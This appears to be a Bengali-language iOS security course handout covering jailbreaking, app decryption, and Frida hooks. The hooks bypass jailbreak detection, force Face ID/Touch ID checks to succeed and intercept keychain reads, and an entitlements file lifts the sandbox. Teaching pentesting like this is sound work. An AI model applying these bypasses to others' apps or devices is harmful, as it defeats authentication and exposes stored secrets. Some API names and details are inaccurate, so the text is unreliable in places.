# ক্লাস ০৫: iOS Security Research — Jailbreak, Sandbox Escape, TrustCache 🍎

> **লেভেল:** Elite | **পূর্বশর্ত:** Objective-C/Swift basics, ARM64, macOS/iOS concept

---

## 🎯 এই ক্লাসে যা শিখব

- iOS security model (Sandbox, entitlements, code signing)
- IPA analysis ও binary reverse engineering
- Jailbreak techniques (checkm8, palera1n)
- Sandbox escape vulnerabilities
- TrustCache ও code signing bypass
- Runtime manipulation with Frida on iOS

---

## 🏗️ iOS Security Model

```
┌─────────────────────────────────────────┐
│         Secure Enclave (T2/M-chip)      │
│  Biometrics, Keys, Secure Boot Chain    │
├─────────────────────────────────────────┤
│         Kernel (XNU) — Ring 0           │
│  APRR, PAC (Pointer Auth), PPL, KTRR   │
├───────────────────┬─────────────────────┤
│  System Daemons   │  Sandbox (Ring 3)   │
│  (launchd, etc.)  │  Each App isolated  │
├───────────────────┴─────────────────────┤
│         Code Signing + Trust Cache      │
└─────────────────────────────────────────┘

Key Protections:
- AMFI (Apple Mobile File Integrity): Code signing enforce করে
- Sandbox: প্রতিটি app তার নিজের container-এ সীমাবদ্ধ
- ASLR + PIE: Address randomization
- Stack Canaries: Stack protection
- PAC (iOS 14+): Pointer authentication
```

---

## 🔍 IPA Analysis

```bash
# 1. IPA extract করুন
unzip target.ipa -d target_extracted/
cd target_extracted/Payload/TargetApp.app/

# 2. Mach-O binary analyze করুন
file TargetApp
otool -h TargetApp  # Mach-O header
otool -l TargetApp | grep -A 5 LC_ENCRYPTION  # Encrypted?

# 3. Entitlements দেখুন
codesign -d --entitlements - TargetApp
ldid -e TargetApp  # জুড়িয়া দেওয়া entitlements

# 4. Strings খুঁজুন
strings TargetApp | grep -i "password\|api\|secret\|token"
strings TargetApp | grep "http"

# 5. Class-dump (Objective-C)
class-dump -H TargetApp -o headers/
ls headers/  # .h files = class interfaces

# 6. Dependencies
otool -L TargetApp  # Linked libraries
```

### Decrypting App Store Apps

```bash
# Jailbroken device প্রয়োজন

# frida-ios-dump ব্যবহার করুন
git clone https://github.com/AloneMonkey/frida-ios-dump
cd frida-ios-dump
pip install -r requirements.txt

# Decrypt ও dump করুন
python3 dump.py com.target.app

# বা Clutch ব্যবহার করুন (on device)
ssh root@<device_ip>
Clutch -d com.target.app
# → /private/var/tmp/clutch/<app>.ipa
```

---

## 🔓 Jailbreak Techniques

### checkm8 (Hardware-based)

```bash
# checkm8: A5-A11 chip bootrom vulnerability
# Unpatchable কারণ ROM-এ আছে

# palera1n jailbreak (iOS 15-16, A8-A11)
# https://github.com/palera1n/palera1n

# Mac/Linux:
sudo systemctl stop usbmuxd
sudo palera1n -c  # rootless jailbreak

# SSH access করুন
ssh mobile@<device_ip>
# default password: alpine
```

### Kernel Exploit Flow

```
1. userland bug → initial code exec (arbitrary read/write)
2. KASLR defeat → kernel slide leak
3. Kernel read/write primitive
4. PPL bypass (page protection layer)
5. TrustCache manipulation → unsigned code allowed
6. Sandbox escape → full filesystem access
7. AMFI bypass → run without restrictions
```

---

## 🧪 Frida on iOS

```python
#!/usr/bin/env python3
import frida

# iOS device-এ Frida server চালাতে হবে
# ssh দিয়ে install করুন: dpkg -i frida_server.deb

hook_script = """
// Objective-C method hooking
ObjC.schedule(ObjC.mainQueue, function() {

    // 1. Keychain পড়ুন
    var SecItemCopyMatching = new NativeFunction(
        Module.findExportByName('Security', 'SecItemCopyMatching'),
        'int', ['pointer', 'pointer']
    );

    // Intercept keychain reads
    Interceptor.attach(
        Module.findExportByName('Security', 'SecItemCopyMatching'),
        {
            onEnter: function(args) {
                console.log('[*] SecItemCopyMatching called!');
                // args[0] = query dict
            },
            onLeave: function(retval) {
                console.log('[*] Return: ' + retval);
            }
        }
    );

    // 2. Jailbreak detection bypass
    var bundleClass = ObjC.use('NSBundle');
    var mainBundle = bundleClass.mainBundle();

    // NSFileManager check bypass
    var NSFileManager = ObjC.use('NSFileManager');
    var defaultManager = NSFileManager.defaultManager();

    var origFileExists = NSFileManager['- fileExistsAtPath:'];

    // Hook fileExistsAtPath
    Interceptor.attach(origFileExists.implementation, {
        onEnter: function(args) {
            var path = ObjC.Object(args[2]).toString();
            if (path.includes('Cydia') || path.includes('substrate') ||
                path.includes('/bin/bash') || path.includes('MobileSubstrate')) {
                console.log('[*] JB check bypassed for: ' + path);
                // Override return value
                this.isSuspicious = true;
            }
        },
        onLeave: function(retval) {
            if (this.isSuspicious) {
                retval.replace(0);  // Return NO (false)
            }
        }
    });

    // 3. TouchID/FaceID bypass
    var LAContext = ObjC.use('LAContext');
    Interceptor.attach(
        LAContext['- evaluatePolicy:localizedReason:reply:'].implementation,
        {
            onEnter: function(args) {
                // reply block capture করুন
                var replyBlock = new ObjC.Block(args[4]);
                var originalImp = replyBlock.implementation;

                // Immediately call with success
                replyBlock.implementation = function(result, error) {
                    console.log('[*] Biometric auth bypassed!');
                    originalImp(1, null);  // 1 = success
                };
            }
        }
    );
});
"""

device = frida.get_usb_device()
pid = device.spawn(["com.target.app"])
session = device.attach(pid)
script = session.create_script(hook_script)
script.load()
device.resume(pid)
print("[*] iOS hooks active!")
input()
```

---

## 🔐 TrustCache Manipulation

```bash
# TrustCache: কোন binaries AMFI ছাড়া চলতে পারে তার list

# trustcachectl (jailbreak tool)
# Custom binary TrustCache-এ add করুন

# 1. Binary এর CDHash বের করুন
codesign -dvvv target_binary 2>&1 | grep CDHash

# 2. TrustCache patching (kernel level)
# tccd bypass: entitlement manipulation
# ent.plist তৈরি করুন:
cat > ent.plist << EOF
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" ...>
<plist version="1.0">
<dict>
  <key>platform-application</key><true/>
  <key>com.apple.private.security.no-sandbox</key><true/>
  <key>com.apple.private.skip-library-validation</key><true/>
</dict>
</plist>
EOF

ldid -S ent.plist evil_binary
```

---

## 🛠️ iOS Hacking Tools

| Tool                  | ব্যবহার                   |
| --------------------- | ------------------------- |
| **Frida**             | Runtime instrumentation   |
| **Objection**         | Frida wrapper             |
| **Hopper/IDA Pro**    | Binary disassembly        |
| **class-dump**        | ObjC headers extract      |
| **Cycript**           | Runtime JS/ObjC REPL      |
| **ldid**              | Code signing manipulation |
| **Filza**             | Jailbreak file manager    |
| **iSpy**              | Cydia app analysis        |
| **SSL Kill Switch 3** | SSL Pinning bypass        |

---

## ✅ চেকলিস্ট

- [ ] IPA unpack ও static analysis করেছি
- [ ] Jailbreak detect করেছি কোন mechanism ব্যবহার হচ্ছে
- [ ] Frida দিয়ে Jailbreak detection bypass করেছি
- [ ] SSL Pinning bypass করেছি
- [ ] Keychain contents dump করেছি
- [ ] BiometricPrompt bypass করেছি
- [ ] TrustCache concept বুঝেছি
- [ ] Hopper/Ghidra দিয়ে binary analyze করেছি
